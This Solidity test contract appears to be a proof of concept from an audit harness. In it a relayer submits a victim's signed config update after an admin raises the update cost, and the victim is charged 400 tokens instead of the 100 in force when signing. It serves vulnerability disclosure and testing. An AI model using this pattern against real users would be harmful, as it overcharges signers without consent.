// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9109_L05_r1 is ExhibitHarness {
    address internal victim = vm.addr(0xA11CE);
    address internal relayer = address(0xBEEF);

    bytes32 internal constant PROJECT = keccak256("proj-update-cost");
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";
    string internal constant UPDATED = "updated-config";
    string internal constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        _victim(victim);
        _attacker(relayer);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();
        bytes32 requestID = _createDeployment();
        bytes memory sig = _signUpdate();

        _raiseUpdateCost();

        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJECT, requestID, UPDATED, sig
        );
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, 400e18, "victim charged execution-time update cost");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            PROJECT, PROPOSAL, workerAddress, SERVER, address(mockToken)
        );
    }

    function _signUpdate() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT, UPDATED, UPDATE_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _raiseUpdateCost() private {
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 400e18);
    }
}
